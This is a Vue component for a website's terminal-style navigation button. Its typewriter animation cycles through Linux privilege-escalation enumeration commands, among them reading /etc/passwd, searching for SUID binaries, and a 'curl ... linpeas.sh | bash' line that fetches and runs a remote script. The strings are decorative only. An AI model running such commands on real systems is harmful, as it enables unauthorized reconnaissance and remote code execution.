<template>
  <button
    type="button"
    class="terminal-prompt"
    :aria-label="'Open navigation'"
    @click="ui.togglePalette"
  >
    <span class="user">root@0xj4f</span><span>:&nbsp;</span><span class="command cycle">{{ output }}</span><span class="command static">cd&nbsp;</span><span class="cursor" aria-hidden="true"></span>
  </button>
</template>

<script setup>
import { useTypewriter } from '@/composables/useTypewriter.js'
import { useUiStore } from '@/stores/ui.js'

const ui = useUiStore()

const phrases = [
  'whoami',
  'ls -latr /home',
  'ls -latr /opt',
  'cat /etc/passwd | grep sh',
  'sudo -l',
  'find / -perm -4000 -type f 2>/dev/null',
  'getcap -r / 2>/dev/null',
  'cat /etc/crontab && ls -la /etc/cron*',
  'curl http://10.10.10.10/linpeas.sh | bash'
]

const { output } = useTypewriter({ phrases, speed: 55, pause: 1800, deleteSpeed: 28 })
</script>
